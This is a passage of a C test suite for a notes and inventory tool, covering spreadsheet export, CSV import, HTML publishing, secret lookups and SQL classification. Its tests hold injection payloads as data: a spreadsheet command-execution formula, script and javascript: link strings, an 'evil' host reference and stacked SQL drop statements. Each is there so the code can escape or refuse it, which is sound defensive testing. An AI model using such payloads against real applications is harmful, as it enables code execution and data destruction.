        snprintf(l, sizeof l, "line %d\n", i);
        buf_adds(&big1, l);
        snprintf(l, sizeof l, "line %d%s\n", i, i % 3 ? "" : "x");
        buf_adds(&big2, l);
    }
    t = inv_diff(big1.s, big2.s, "o", "n", 3, &ad, &rm);
    CHECK(ad == 1000 && rm == 1000, "diff: many changes (%d, %d)", ad, rm);
    free(t);
    buf_free(&big1);
    buf_free(&big2);
}


/* The zip's entries: name -> data, checking each one's CRC and the
 * directory against the files' own headers. Returns how many, or -1. */
static uint32_t ucrc(const unsigned char *p, size_t n)
{
    uint32_t c = 0xFFFFFFFFu;
    for (size_t i = 0; i < n; i++) {
        c ^= p[i];
        for (int k = 0; k < 8; k++)
            c = c & 1 ? 0xEDB88320u ^ (c >> 1) : c >> 1;
    }
    return c ^ 0xFFFFFFFFu;
}

static uint32_t rd32(const unsigned char *p) { return p[0] | p[1] << 8 | p[2] << 16 | (uint32_t)p[3] << 24; }
static unsigned rd16(const unsigned char *p) { return p[0] | p[1] << 8; }

static int zip_check(const unsigned char *z, size_t len, const char *want, char **got)
{
    if (len < 22 || rd32(z + len - 22) != 0x06054b50)
        return -1;
    unsigned n = rd16(z + len - 22 + 10);
    uint32_t dir = rd32(z + len - 22 + 16), dlen = rd32(z + len - 22 + 12);
    if ((size_t)dir + dlen != len - 22)
        return -1;
    const unsigned char *d = z + dir;
    *got = NULL;
    for (unsigned i = 0; i < n; i++) {
        if (rd32(d) != 0x02014b50)
            return -1;
        uint32_t crc = rd32(d + 16), size = rd32(d + 20), at = rd32(d + 42);
        unsigned nl = rd16(d + 28);
        const unsigned char *h = z + at;
        if (rd32(h) != 0x04034b50 || rd16(h + 26) != nl || memcmp(h + 30, d + 46, nl))
            return -1;
        const unsigned char *data = h + 30 + nl + rd16(h + 28);
        if (ucrc(data, size) != crc || rd32(h + 14) != crc)
            return -1;
        if (want && nl == strlen(want) && !memcmp(d + 46, want, nl))
            *got = xstrndup((const char *)data, size);
        d += 46 + nl + rd16(d + 30) + rd16(d + 32);
    }
    return (int)n;
}

/* An imported host's value for `key`, or "". */
static const char *get_kv_test(const ImportHost *h, const char *key)
{
    for (size_t i = 0; i < h->keys.len; i++)
        if (!strcmp(h->keys.items[i], key))
            return h->vals.items[i];
    return "";
}

static void test_xlsx(void)
{
    char col[8];
    xlsx_col_name(0, col, sizeof col);
    CHECK(!strcmp(col, "A"), "xlsx: column 0 is A");
    xlsx_col_name(25, col, sizeof col);
    CHECK(!strcmp(col, "Z"), "xlsx: 25 is Z");
    xlsx_col_name(26, col, sizeof col);
    CHECK(!strcmp(col, "AA"), "xlsx: 26 is AA");
    xlsx_col_name(16383, col, sizeof col);
    CHECK(!strcmp(col, "XFD"), "xlsx: the last column is XFD: %s", col);
    CHECK(xlsx_serial("1900-03-01") == 61, "xlsx: Excel's 1900-03-01 is 61 (%g)",
          xlsx_serial("1900-03-01"));
    CHECK(xlsx_serial("2026-12-03") == 46359, "xlsx: 2026-12-03 is 46359 (%g)",
          xlsx_serial("2026-12-03"));
    CHECK(xlsx_serial("2026-12-03 12:00") == 46359.5, "xlsx: noon is .5");
    CHECK(xlsx_serial("2026-12-03T06:00:00") == 46359.25, "xlsx: a T and seconds");
    CHECK(xlsx_serial("2026-02-29") < 0 && xlsx_serial("2026-13-01") < 0 &&
          xlsx_serial("2026-12-03x") < 0 && xlsx_serial("26-12-03") < 0 &&
          xlsx_serial("2026-12-03 25:00") < 0 && xlsx_serial("") < 0,
          "xlsx: not dates");

    Xlsx *x = xlsx_new();
    xlsx_sheet(x, "Hosts: lab/core?");
    xlsx_sheet(x, "hosts- lab-core-");      /* (the same, once cleaned: numbered) */
    xlsx_sheet(x, "a name that is far longer than thirty-one characters");
    xlsx_sheet(x, "''");
    xlsx_sheet(x, "\xC5\x9B\xC5\xBA");     /* (śź: their low bytes are [ and :, kept) */
    CHECK(!strcmp(xlsx_sheet_name(x, 0), "Hosts- lab-core-") &&
          !strcmp(xlsx_sheet_name(x, 1), "hosts- lab-core- (2)") &&
          strlen(xlsx_sheet_name(x, 2)) == 31 && !strcmp(xlsx_sheet_name(x, 3), "Sheet4") &&
          !strcmp(xlsx_sheet_name(x, 4), "\xC5\x9B\xC5\xBA"),
          "xlsx: sheet names made fit: %s | %s | %s | %s", xlsx_sheet_name(x, 0),
          xlsx_sheet_name(x, 1), xlsx_sheet_name(x, 2), xlsx_sheet_name(x, 3));
    xlsx_use(x, 0);
    xlsx_row(x);
    xlsx_text(x, "name", XS_HEAD);
    xlsx_text(x, "when", XS_HEAD);
    xlsx_header_row(x);
    xlsx_row(x);
    xlsx_text(x, "=cmd|' /C calc'!A0 & <b> \"q\" \x01\xff", XS_TEXT);
    xlsx_date(x, "2026-12-03 14:02", XS_DATE);
    xlsx_row(x);
    xlsx_formula(x, "SUM(B2:B2)", 46359.5847, XS_TOTAL);
    xlsx_link(x, "r1", "obsidian://open?vault=v&file=a\"b");
    xlsx_list(x, 0, 10, "ssh,telnet");
    size_t len;
    unsigned char *z = xlsx_bytes(x, &len);
    char *sheet = NULL;
    int n = zip_check(z, len, "xl/worksheets/sheet1.xml", &sheet);
    CHECK(n == 12, "xlsx: a zip of 12 parts, each CRC right (%d)", n);
    CHECK(sheet && strstr(sheet, "t=\"inlineStr\"><is><t xml:space=\"preserve\">=cmd|' /C "
                                 "calc'!A0 &amp; &lt;b&gt; &quot;q&quot; \xEF\xBF\xBD</t>"),
          "xlsx: text is text (a leading = too), escaped, a control character dropped, bad "
          "UTF-8 replaced: %s", sheet ? sheet : "");
    CHECK(sheet && strstr(sheet, "<f>SUM(B2:B2)</f>") && strstr(sheet, "HYPERLINK(&quot;"
          "obsidian://open?vault=v&amp;file=a&quot;&quot;b&quot;,&quot;r1&quot;)"),
          "xlsx: formulas, a link's quotes doubled: %s", sheet ? sheet : "");
    CHECK(sheet && strstr(sheet, "state=\"frozen\"") && strstr(sheet, "<autoFilter ref=\"A1:B3\"/>")
          && strstr(sheet, "sqref=\"A2:A11\"><formula1>&quot;ssh,telnet&quot;</formula1>"),
          "xlsx: the header frozen, a filter, the drop-down list");
    free(sheet);
    char *wb = NULL;
    zip_check(z, len, "xl/workbook.xml", &wb);
    CHECK(wb && strstr(wb, "_xlnm._FilterDatabase") && strstr(wb, "'Hosts- lab-core-'!$A$1:$B$3"),
          "xlsx: the filter's name in the workbook");
    free(wb);
    free(z);
    xlsx_free(x);

    /* import: Excel's CSV, the ' guard, computed columns, --replace */
    ImportSet s = {0};
    inv_import(IMPORT_CSV, "\xEF\xBB\xBFname;host;model;warranty;note;last_connected\n"
               "r2;10.0.0.2;'=SUM(1);20.12.2027 00:00:00;hosts/lab/r2;2026-12-01\n"
               "r3;10.0.0.3;x;12/20/2027;spare, in the cupboard;\n", &s);
    CHECK(s.len == 2 && !strcmp(get_kv_test(&s.items[0], "model"), "=SUM(1)") &&
          !strcmp(get_kv_test(&s.items[0], "warranty"), "2027-12-20") &&
          !*get_kv_test(&s.items[0], "note") && !*get_kv_test(&s.items[0], "last_connected") &&
          !strcmp(get_kv_test(&s.items[1], "note"), "spare, in the cupboard") &&
          !strcmp(get_kv_test(&s.items[1], "warranty"), "2027-12-20"),
          "csv: a BOM, ;, the guard off, dates as spreadsheets write them, a path in note "
          "left out but words kept");
    StrVec ch = {0};
    char *r = inv_note_replace("---\nhost: 10.0.0.9\nmodel: \"old one\"\ntags:\n  - core\n"
                               "warranty: 2026-12-20\n---\n# r2\n\n- [ ] Renew or replace r2: "
                               "its warranty ends 2026-12-20 \xF0\x9F\x93\x85 2026-11-20\n",
                               &s.items[0], &ch);
    CHECK(strstr(r, "host: 10.0.0.2\n") && strstr(r, "model: =SUM(1)\n") &&
          strstr(r, "tags:\n  - core\n") && strstr(r, "warranty: 2027-12-20\n") &&
          strstr(r, "its warranty ends 2027-12-20 \xF0\x9F\x93\x85 2027-11-20\n") &&
          ch.len == 3 && !strcmp(ch.items[1], "model: old one -> =SUM(1)"),
          "replace: values changed, lists kept, the task moved: %s", r);
    free(r);
    sv_free(&ch);
    r = inv_note_replace("no frontmatter\n", &s.items[0], &ch);
    CHECK(!strcmp(r, "no frontmatter\n") && !ch.len, "replace: no frontmatter: as it was");
    free(r);
    inv_import_free(&s);
}

static int pub_test_link(void *ctx, const char *target, int md, int embed, char *href, size_t n)
{
    (void)ctx;
    (void)md;
    if (!strcmp(target, "Known") || !strcmp(target, "dir/Known.md"))
        snprintf(href, n, "Known.html");
    else if (!strcmp(target, "pic.png"))
        snprintf(href, n, "_files/pic.png");
    else
        return 0;
    return embed && !strcmp(target, "pic.png") ? 2 : 1;
}

static char *pub_html(const char *md)
{
    Buf b = {0};
    pub_render(md, 0, pub_test_link, NULL, &b);
    return buf_take(&b);
}

static void test_spell(void)
{
    static const char *const cases[][2] = {
        { "Teh word", "^Teh word" },
        { "---\ntitle: Wrng\n---\nbody", "^   \n^           \n^   \n^body" },
        { "a `cmd x` b", "^a         b" },
        { "```sh\nmispeled\n```\nok", "^     \n^        \n^   \n^ok" },
        { "see [[Note|shwn]] and [[Other]]", "^see        shwn   and          " },
        { "a [txt](http://x.y/z) b", "^a [txt" "                " "b" },
        { "at 10.0.0.1 and CHG0042", "^at          and        " },
        { "go https://exmple.com now", "^go                    now" },
        { "#tagg and # heading", "^      and # heading" },
        { "it doesn't and Marta's", "^it         and        " },
        { "<b>x</b>", "^   x    " },
        { "a\tb\r\nc", "^a b\n^c" },
    };
    for (size_t i = 0; i < sizeof cases / sizeof cases[0]; i++) {
        Buf b = {0};
        spell_mask(cases[i][0], &b);
        while (b.len && b.s[b.len - 1] == '\n')
            b.s[--b.len] = '\0';
        CHECK(b.s && !strcmp(b.s, cases[i][1]), "spell_mask %zu: '%s' (got '%s')", i,
              cases[i][1], b.s ? b.s : "");
        buf_free(&b);
    }
    const char *answer = "@(#) International Ispell Version 3.2.06\n"
                         "& Teh 3 1: The, Tea, Ten, Toe\n*\n\n"
                         "\n"
                         "*\n# Zzxq 5\n& Marta 1 9: Martha\n\n";
    SpellMisses m = {0};
    spell_parse(answer, "marta\n", 2, &m);
    CHECK(m.len == 2, "two misses (%zu)", m.len);
    if (m.len == 2) {
        CHECK(m.items[0].line == 1 && m.items[0].col == 1 && !strcmp(m.items[0].word, "Teh") &&
              !strcmp(m.items[0].suggest, "The, Tea"), "& line: %zu %zu %s '%s'",
              m.items[0].line, m.items[0].col, m.items[0].word, m.items[0].suggest);
        CHECK(m.items[1].line == 3 && m.items[1].col == 5 && !strcmp(m.items[1].word, "Zzxq") &&
              !m.items[1].suggest[0], "# line: %zu %zu %s", m.items[1].line, m.items[1].col,
              m.items[1].word);
    }
    spell_free(&m);
    spell_parse("", NULL, 5, &m);
    CHECK(m.len == 0, "an empty answer");
    spell_parse("& x", NULL, 5, &m);
    CHECK(m.len == 0, "a cut line");
    spell_free(&m);
}

static void test_publish(void)
{
    static const char *const cases[][2] = {
        { "# Title", "<h1 id=\"title\">Title</h1>" },
        { "## A b: c!", "<h2 id=\"a-b-c\">A b: c!</h2>" },
        { "<script>x</script>", "&lt;script&gt;x&lt;/script&gt;" },
        { "a <b onclick=\"x\">", "a &lt;b onclick=&quot;x&quot;&gt;" },
        { "[x](javascript:alert(1))", "<span class=\"unpublished\">x</span>" },
        { "[x](data:text/html,hi)", "<span class=\"unpublished\">x</span>" },
        { "[x](https://e.com/a?b=1&c=\"2\")", "href=\"https://e.com/a?b=1&amp;c=&quot;2&quot;\"" },
        { "[[Known]]", "<a class=\"internal\" href=\"Known.html\">Known</a>" },
        { "[[Known#Some Heading|see]]", "href=\"Known.html#some-heading\">see</a>" },
        { "[[Gone]]", "<span class=\"unpublished\">Gone</span>" },
        { "![[pic.png]]", "<img src=\"_files/pic.png\" alt=\"pic.png\">" },
        { "[k](dir/Known.md)", "href=\"Known.html\">k</a>" },
        { "**b** *i* ~~s~~ ==m== `c<d`", "<strong>b</strong> <em>i</em> <del>s</del> <mark>m</mark> <code>c&lt;d</code>" },
        { "snake_case_word", "snake_case_word" },
        { "- [ ] todo\n- [x] done", "<input type=\"checkbox\" disabled> todo" },
        { "- a\n  - b", "<li>a\n<ul>\n<li>b</li>" },
        { "1. one\n2. two", "<ol>\n<li>one</li>\n<li>two</li>\n</ol>" },
        { "```sh\necho <x>\n```", "<pre><code class=\"language-sh\">echo &lt;x&gt;\n</code></pre>" },
        { "```\n## not a heading\n```", "<pre><code>## not a heading\n</code></pre>" },
        { "| a | b |\n|---|---|\n| `x|y` | 2 |", "<td><code>x|y</code></td><td>2</td>" },
        { "> [!note] Hi\n> body", "<div class=\"callout callout-note\"><p class=\"callout-title\">Hi</p>" },
        { "> quoted", "<blockquote>\n<p>quoted</p>\n</blockquote>" },
        { "line one\nline two", "<p>line one<br>\nline two</p>" },
        { "---", "<hr>" },
        { "see https://x.org/p.", "<a href=\"https://x.org/p\" rel=\"noopener noreferrer\">https://x.org/p</a>." },
        { "#tag/sub and a#not", "<span class=\"tag\">#tag/sub</span> and a#not" },
        { "```sh\nunclosed", "<pre><code class=\"language-sh\">unclosed\n</code></pre>" },
        { "``` x\" onmouseover=\"y\n```", "class=\"language-x&quot;\"" },
        { "a\x01" "b\rc", "<p>abc</p>" },
        { "| a |\n|---|\n| [[Known\\|see]] |", "<td><a class=\"internal\" href=\"Known.html\">see</a></td>" },
        { "a\n\n<!-- cnotes:x -->\n<!-- two\nlines -->\nb", "<p>a</p>\n<p>b</p>" },
        { "<!-- no end", "&lt;!-- no end" },
    };
    for (size_t i = 0; i < sizeof cases / sizeof cases[0]; i++) {
        char *h = pub_html(cases[i][0]);
        CHECK(strstr(h, cases[i][1]) != NULL, "publish: %s -> '%s' (got '%s')", cases[i][0],
              cases[i][1], h);
        free(h);
    }
    char *h = pub_html("x [click](javascript:alert(1)) y");
    CHECK(!strstr(h, "javascript") || !strstr(h, "href=\"javascript"), "no javascript: href");
    CHECK(strstr(h, "</span> y") != NULL, "a balanced ) closes the address: %s", h);
    free(h);
    Buf deep = {0};
    for (int i = 0; i < 200; i++)
        buf_adds(&deep, "> ");
    buf_adds(&deep, "x");
    h = pub_html(deep.s);
    CHECK(h != NULL && strstr(h, "x"), "deep quotes: no crash");
    free(h);
    buf_free(&deep);
    Buf u = {0};
    pub_url(&u, "a b/c#d?.html");
    CHECK(u.s && !strcmp(u.s, "a%20b/c%23d%3F.html"), "pub_url: %s", u.s ? u.s : "");
    buf_free(&u);
    char slug[64];
    pub_slug("  ", 2, slug, sizeof slug);
    CHECK(!strcmp(slug, "section"), "an empty slug: %s", slug);
}

static void test_secrets(void)
{
    static const char *const good[][2] = {
        { "pass:network/sw01", "pass show network/sw01" },
        { "keepassxc:Lab/box", "keepassxc-cli show -s -a password /k.kdbx Lab/box" },
        { "bw:sw01", "bw get password sw01" },
        { "op:Private/sw01", "op read op://Private/sw01/password" },
        { "op:Private/sw01/admin pw", "op read op://Private/sw01/admin pw" },
        { "op:op://V/I/f", "op read op://V/I/f" },
        { "secret-tool:service sw01 user admin", "secret-tool lookup service sw01 user admin" },
    };
    for (size_t i = 0; i < sizeof good / sizeof good[0]; i++) {
        StrVec v = {0};
        char err[200] = "";
        int rc = secret_argv(good[i][0], "/k.kdbx", &v, err, sizeof err);
        Buf b = {0};
        for (size_t k = 0; k < v.len; k++) {
            buf_adds(&b, k ? " " : "");
            buf_adds(&b, v.items[k]);
        }
        CHECK(rc == 0 && b.s && !strcmp(b.s, good[i][1]), "secret %s -> '%s' (%s)", good[i][0],
              b.s ? b.s : "", err);
        buf_free(&b);
        sv_free(&v);
    }
    static const char *const bad[] = {
        "pass:", "pass:-x", "pass:a\nb", "gopass:x", "x", "", "op:https://evil/x",
        "secret-tool:service", "secret-tool:service -x a b", "bw:--session", NULL };
    for (size_t i = 0; bad[i]; i++) {
        StrVec v = {0};
        char err[200] = "";
        CHECK(secret_argv(bad[i], "/k.kdbx", &v, err, sizeof err) == -1 && v.len == 0 && err[0],
              "secret refused: '%s'", bad[i]);
        sv_free(&v);
    }
    StrVec v = {0};
    char err[200] = "";
    CHECK(secret_argv("keepassxc:box", "", &v, err, sizeof err) == -1 &&
          strstr(err, "keepassxc_database"), "keepassxc needs its database: %s", err);
    sv_free(&v);
    CHECK(!strcmp(secret_program("keepassxc:x"), "keepassxc-cli") && !secret_program("y:z"),
          "secret's program");
    char pw[16];
    CHECK(secret_first_line("abc\nmore\n", 9, pw, sizeof pw) == 0 && !strcmp(pw, "abc"),
          "first line");
    CHECK(secret_first_line("abc\r\n", 5, pw, sizeof pw) == 0 && !strcmp(pw, "abc"), "CRLF");
    CHECK(secret_first_line("\nx", 2, pw, sizeof pw) == -1, "empty first line");
    CHECK(secret_first_line("0123456789abcdefXYZ", 19, pw, sizeof pw) == -1, "too long");
    CHECK(secret_prompt_is_password("admin@sw01's password: "), "a login's password");
    CHECK(secret_prompt_is_password("Password: "), "keyboard-interactive");
    CHECK(!secret_prompt_is_password("Enter passphrase for key '/r/.ssh/id': "), "a key's");
    CHECK(!secret_prompt_is_password("Are you sure you want to continue connecting "
                                     "(yes/no/[fingerprint])? "), "a host key");
    CHECK(!secret_prompt_is_password("Verification code: "), "a one-time code");
    CHECK(!secret_prompt_is_password("(admin@sw01) Password + OTP token: "), "password+token");
    memcpy(pw, "secret", 7);
    secret_wipe(pw, sizeof pw);
    CHECK(pw[0] == 0 && pw[5] == 0, "wiped");
}

static void test_dbs(void)
{
    char verb[40];
    static const char *const reads[] = {
        "select 1", "  SELECT name FROM t WHERE x = 'delete'", "with a as (select 1) select * from a",
        "-- update t\nselect 1", "/* drop */ select 2;", "show tables", "describe t",
        "explain select 1", "pragma table_info(t)", "values (1)", "select 1; select 2;",
        "(select 1) union (select 2)", "select \"update\" from t", "select replace(a, 'x', 'y') from t",
        "select created_at, updated_by from t", "", NULL };
    for (size_t i = 0; reads[i]; i++)
        CHECK(db_sql_reads(reads[i], verb, sizeof verb), "sql reads: %s", reads[i]);
    static const char *const writes[][2] = {
        { "delete from t", "delete" }, { "UPDATE t SET a = 1", "UPDATE" },
        { "select 1; drop table t", "drop" }, { "with x as (delete from t returning *) select * from x", "delete" },
        { "select * into t2 from t", "into" }, { "explain analyze delete from t", "analyze" },
        { "pragma journal_mode = wal", "pragma" }, { "select * from t for update", "update" },
        { "insert into t values (';')", "insert" }, { "vacuum", "vacuum" }, { "attach 'x' as y", "attach" },
        { "begin; update t set a = 1; commit", "begin" }, { "/* hi */ truncate t", "truncate" },
        { "select 1 /* ; */ ; delete from t", "delete" }, { "call p()", "call" },
        { "select 1 --1; delete from t", "delete" },
    };
    for (size_t i = 0; i < sizeof writes / sizeof writes[0]; i++)
        CHECK(!db_sql_reads(writes[i][0], verb, sizeof verb) && !strcmp(verb, writes[i][1]),
              "sql writes: %s (verb %s)", writes[i][0], verb);

    StrVec *rows;
    size_t n = db_parse(DBF_CSV, "a,b\n1,\"x, \"\"y\"\"\nz\"\n2,\n", &rows);
    CHECK(n == 3 && !strcmp(rows[1].items[1], "x, \"y\"\nz") && rows[2].len == 2 &&
          !rows[2].items[1][0], "db: CSV, quotes and a line break in a field, an empty last one");
    db_rows_free(rows, n);
    n = db_parse(DBF_TSV, "id\tnote\n1\ta\\tb\\nc\\\\d\n2\tNULL\n", &rows);
    CHECK(n == 3 && !strcmp(rows[1].items[1], "a\tb\nc\\d") && !strcmp(rows[2].items[1], "NULL"),
          "db: mysql's batch output unescaped");
    db_rows_free(rows, n);
    n = db_parse(DBF_MSSQL, "id\tname\n--\t----\n1\tAnn\n\n", &rows);
    CHECK(n == 2 && !strcmp(rows[0].items[1], "name") && !strcmp(rows[1].items[1], "Ann"),
          "db: sqlcmd's dashes and blank lines left out");
    db_rows_free(rows, n);
    n = db_parse(DBF_CSV, "", &rows);
    CHECK(n == 0, "db: no output, no rows");
    db_rows_free(rows, n);

    n = db_parse(DBF_CSV, "k,v\na|b,c\nd,e\n", &rows);
    Buf md = {0};
    db_markdown(&md, rows, n, 1);
    CHECK(md.s && !strcmp(md.s, "| k | v |\n|---|---|\n| a\\|b | c |\n\n(1 more row not kept here)\n"),
          "db: a Markdown table, | escaped, the rest counted: %s", md.s ? md.s : "");
    buf_free(&md);
    db_rows_free(rows, n);

    StrVec *cols, *fks;
    size_t nc = db_parse(DBF_CSV, "t,c,type,null,key\norders,id,int,NO,PRI\norders,cust,int,YES,\n"
                                  "customers,id,int,NO,PRI\n", &cols);
    size_t nf = db_parse(DBF_CSV, "t,c,rt,rc\norders,cust,customers,id\n", &fks);
    Buf blk = {0};
    db_table_block(&blk, "orders", cols + 1, nc - 1, fks + 1, nf - 1, "databases/shop");
    CHECK(blk.s && strstr(blk.s, "| id | int | not null | primary |") &&
          strstr(blk.s, "| cust | int |  | -> customers.id |") &&
          strstr(blk.s, "- cust -> [[databases/shop/customers|customers]].id") &&
          !strstr(blk.s, "| id | int | not null | primary |\n| id"),
          "db: a table's block: columns, keys, links: %s", blk.s ? blk.s : "");
    char *note = db_table_note("orders", "hosts/shop", "shop", blk.s);
    CHECK(strstr(note, "table: \"orders\"\ndatabase: \"[[hosts/shop|shop]]\"\n---\n# orders\n") &&
          strstr(note, "## Notes"), "db: a table's note");
    char *edited = xstrdup(note);
    Buf ed = {0};
    buf_adds(&ed, "mine above\n");
    buf_adds(&ed, edited);
    buf_adds(&ed, "mine below\n");
    Buf blk2 = {0};
    buf_adds(&blk2, DB_MARK_START "\nnew\n" DB_MARK_END "\n");
    char *m = db_table_merge(ed.s, blk2.s);
    CHECK(strstr(m, "mine above\n") && strstr(m, "mine below\n") && strstr(m, "\nnew\n") &&
          !strstr(m, "| cust |"), "db: an import again: the block replaced, the rest kept");
    free(m);
    m = db_table_merge("no marks\n", blk2.s);
    CHECK(!strncmp(m, "no marks\n\n" DB_MARK_START, 10 + strlen(DB_MARK_START)),
          "db: no marks: the block added at the end");
    free(m);
    buf_free(&blk2);
    buf_free(&ed);
    free(edited);
    free(note);
    buf_free(&blk);
    db_rows_free(cols, nc);
    db_rows_free(fks, nf);

    /* sessions */
    CHECK(hosts_proto_parse("postgresql") == PROTO_POSTGRES && hosts_proto_parse("MariaDB") ==
          PROTO_MYSQL && hosts_proto_parse("sqlserver") == PROTO_MSSQL &&
          hosts_proto_parse("mongodb") == PROTO_MONGO && hosts_proto_parse("nope") < 0,
          "protocols: the databases' names and their other names");
    CHECK(hosts_default_port(PROTO_POSTGRES) == 5432 && hosts_default_port(PROTO_SQLITE) == 0 &&
          hosts_default_port(PROTO_REDIS) == 6379, "protocols: default ports");
    NewSession ns;
    char err[300];
    CHECK(hosts_parse_new("prod/postgres://ann@db01:5433/shop", &ns, err, sizeof err) == 0 &&
          ns.proto == PROTO_POSTGRES && !strcmp(ns.folder, "prod") && !strcmp(ns.name, "db01") &&
          !strcmp(ns.port, "5433") && !strcmp(ns.database, "shop") &&
          !strcmp(ns.target, "ann@db01"), "new session: postgres://user@host:port/db (%s)", err);
    CHECK(hosts_parse_new("sqlite:files/shop.db", &ns, err, sizeof err) == 0 &&
          ns.proto == PROTO_SQLITE && !strcmp(ns.file, "files/shop.db") &&
          !strcmp(ns.name, "shop"), "new session: sqlite:FILE");
    CHECK(hosts_parse_new("sqlite:///var/db/app.db", &ns, err, sizeof err) == 0 &&
          !strcmp(ns.file, "/var/db/app.db") && !strcmp(ns.name, "app"),
          "new session: sqlite:///path, as a URL");
    CHECK(hosts_parse_new("mysql://db02/shop;drop", &ns, err, sizeof err) == -1 &&
          hosts_parse_new("sqlite:-x.db", &ns, err, sizeof err) == -1 &&
          hosts_parse_new("sqlite:", &ns, err, sizeof err) == -1,
          "new session: a database or file name that is not one: refused");
}

/* --- course packs --- */

static void put_file(const char *dir, const char *rel, const char *text)
{
    char path[800];
    snprintf(path, sizeof path, "%s/%s", dir, rel);
    cn_mkdir_parents(path);
    FILE *f = fopen(path, "w");
    if (f) {
        fputs(text, f);
        fclose(f);
    }
}

static int load_err(const char *dir, const char *want)
{
    Course c;
    char err[400] = "";
    int rc = course_load(dir, &c, err, sizeof err);
    if (rc == 0)
        course_free(&c);
    int ok = rc != 0 && strstr(err, want) != NULL;
    if (!ok)
        printf("    (load said: \"%s\", wanted \"%s\")\n", err, want);
    return ok;
}

static void test_course(void)
{
    char dir[] = "/tmp/cnotes-course-XXXXXX";
    if (!mkdtemp(dir)) {
        CHECK(0, "mkdtemp");
        return;
    }
    const char *was = getenv("XDG_STATE_HOME");
    char *keep = was ? xstrdup(was) : NULL;
    char state[600], pack[600], vault[600], path[800];
    snprintf(state, sizeof state, "%s/state", dir);
    snprintf(pack, sizeof pack, "%s/pack", dir);
    snprintf(vault, sizeof vault, "%s/vault", dir);
    setenv("XDG_STATE_HOME", state, 1);

    put_file(pack, "course.md", "---\ncourse: demo\ntitle: Demo course\nhosts: [server, infra]\n"
             "ssh_config: lab/ssh_config\ncheck_shell: sudo -n bash -s\nreset: lab/reset\n---\n"
             "# Demo\n\nBring the lab up first.\n");
    put_file(pack, "lab/ssh_config", "Host server\n  HostName 192.0.2.10\n");
    put_file(pack, "lab/reset", "#!/bin/sh\necho reset $1\n");
    put_file(pack, "lessons/01-first-steps.md",
             "# First steps\n\nWhat this is about,\nover two lines.\n\n"
             "## Look around\nRead the note, then `Enter`.\n> More to read,\n> in the note only.\n\n"
             "```sh\nls -l\n```\n\n"
             "## Make a file\nMake `/tmp/x` on server.\n> Any way you like.\n\n"
             "```hint\nAn empty file will do.\n```\n\n"
             "```check\ntest -f /tmp/x\n```\n\n"
             "```solution\ntouch /tmp/x\n```\n\n"
             "## Here\nA local one.\n\n"
             "~~~~check local\ntest -d .\n~~~~\n\n"
             "## Reboot\nReboot server.\n\n"
             "```check rebooted host=infra\n```\n");
    put_file(pack, "lessons/02-storage.md",
             "---\ntitle: Logical volumes\nsection: Local storage\nlearn: pvcreate, lvcreate\n"
             "host: infra\nlab: storage\nneeds: virsh\n---\nIntro.\n\n```setup host=server\nvgcreate x\n```\n"
             "\n## One\nDo it.\n\n"
             "```check\npvs /dev/vdb\n```\n");
    Course c;
    char err[400] = "";
    int rc = course_load(pack, &c, err, sizeof err);
    CHECK(rc == 0, "course_load: %s", err);
    if (rc == 0) {
        CHECK(!strcmp(c.name, "demo") && !strcmp(c.title, "Demo course"), "name and title");
        CHECK(c.hosts.len == 2 && !strcmp(c.hosts.items[1], "infra"), "hosts");
        CHECK(!strcmp(c.check_shell, "sudo -n bash -s"), "check_shell");
        CHECK(c.ssh_config && strstr(c.ssh_config, "/pack/lab/ssh_config") &&
              c.ssh_config[0] == '/', "ssh_config: absolute, in the pack");
        CHECK(c.nlessons == 2, "two lessons, got %zu", c.nlessons);
        const CourseLesson *l = &c.lessons[0];
        CHECK(!strcmp(l->title, "first steps"), "title from the file name: %s", l->title);
        CHECK(!strcmp(l->intro, "What this is about, over two lines."), "intro: %s", l->intro);
        CHECK(!strcmp(l->host, "server") && !l->section && !l->lab, "lesson defaults");
        CHECK(l->nsteps == 4, "4 steps, got %zu", l->nsteps);
        if (l->nsteps == 4) {
            CHECK(l->steps[0].kind == CHECK_NONE && !strcmp(l->steps[0].say,
                  "Read the note, then `Enter`."), "a step with no check: %s", l->steps[0].say);
            CHECK(l->steps[1].kind == CHECK_REMOTE && !strcmp(l->steps[1].check, "test -f /tmp/x\n")
                  && !strcmp(l->steps[1].host, "server"), "a remote check");
            CHECK(l->steps[1].solution && !strcmp(l->steps[1].solution, "touch /tmp/x\n") &&
                  !strcmp(l->steps[1].sol_host, "server"), "its solution");
            CHECK(l->steps[2].kind == CHECK_LOCAL && !l->steps[2].host, "a local check, ~~~~ fence");
            CHECK(l->steps[3].kind == CHECK_REBOOTED && !strcmp(l->steps[3].host, "infra") &&
                  !strcmp(l->steps[3].check, ""), "rebooted, host=infra");
        }
        CHECK(strstr(l->note, "> More to read") && strstr(l->note, "ls -l") && !strstr(l->note, "test -f") &&
              !strstr(l->note, "touch"), "the note keeps other blocks, not checks or solutions");
        const CourseLesson *l2 = &c.lessons[1];
        CHECK(!strcmp(l2->title, "Logical volumes") && !strcmp(l2->section, "Local storage") &&
              !strcmp(l2->lab, "storage") && !strcmp(l2->needs, "virsh") &&
              !strcmp(l2->host, "infra"), "frontmatter");
        CHECK(!strncmp(l2->note, "---\n", 4), "the note keeps its frontmatter");
        CHECK(l2->setup && !strcmp(l2->setup, "vgcreate x\n") && !strcmp(l2->setup_host, "server") &&
              !strstr(l2->note, "vgcreate") && !strcmp(l2->intro, "Intro."),
              "a setup block: kept apart, not in the note or the card");
        CHECK(!c.lessons[0].setup, "no setup");

        char *rel = course_note_rel(&c, 1, "Lessons");
        CHECK(!strcmp(rel, "Lessons/02 Logical volumes.md"), "note rel: %s", rel);
        free(rel);

        /* the vault */
        CHECK(course_write_vault(&c, vault, 0) == 0, "course_write_vault");
        snprintf(path, sizeof path, "%s/Start here.md", vault);
        char *t = read_file(path);
        CHECK(t && strstr(t, "Bring the lab up") && strstr(t, "[[Lessons/01 first steps]]") &&
              strstr(t, "**Local storage**"), "Start here lists the lessons");
        free(t);
        const CourseStep *mk = &c.lessons[0].steps[1];
        CHECK(!strcmp(mk->heading, "Make a file") && mk->hint &&
              !strcmp(mk->hint, "An empty file will do.") && mk->reading &&
              !strcmp(mk->reading, "Any way you like.") &&
              !strcmp(c.lessons[0].steps[0].reading, "More to read, in the note only."),
              "a step's hint block and its reading");
        CHECK(!strcmp(course_step_hint(mk), "An empty file will do.") &&
              !strcmp(course_step_hint(&c.lessons[0].steps[0]), "More to read, in the note only.")
              && !course_step_hint(&c.lessons[1].steps[0]), "the hint: its block, else its reading");
        CHECK(!strstr(c.lessons[0].note, "An empty file will do"), "the hint is not in the note");
        snprintf(path, sizeof path, "%s/Solutions/01 first steps.md", vault);
        struct stat st;
